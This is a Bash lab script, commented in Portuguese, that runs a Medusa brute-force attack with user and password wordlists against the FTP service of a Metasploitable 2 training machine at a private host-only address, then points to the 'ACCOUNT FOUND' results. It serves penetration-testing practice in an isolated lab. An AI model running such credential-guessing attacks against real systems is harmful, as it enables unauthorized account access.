#!/usr/bin/env bash
# =============================================================================
# Cenário 1 - Força bruta em FTP com Medusa
# Alvo: Metasploitable 2 (serviço vsftpd na porta 21)
# Uso educacional em laboratório ISOLADO (rede host-only).
# =============================================================================

# Ajuste o IP do alvo conforme sua rede host-only (ex.: 192.168.56.102)
ALVO="192.168.56.102"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] Iniciando ataque de força bruta FTP contra ${ALVO}:21"
echo "[*] Wordlist de usuários: ${USUARIOS}"
echo "[*] Wordlist de senhas:   ${SENHAS}"
echo

# Parâmetros do Medusa:
#   -h  host alvo
#   -U  arquivo com lista de usuários
#   -P  arquivo com lista de senhas
#   -M  módulo do protocolo (ftp)
#   -t  número de conexões simultâneas (threads)
#   -f  para no primeiro par usuário/senha válido encontrado por host
#   -v 4 nível de verbosidade (mostra tentativas)
medusa -h "${ALVO}" -U "${USUARIOS}" -P "${SENHAS}" -M ftp -t 4 -f -v 4

echo
echo "[*] Ataque concluído. Verifique as linhas com 'ACCOUNT FOUND' acima."
echo "[*] Dica: registre a saída -> medusa ... | tee ../docs/resultado-ftp.txt"
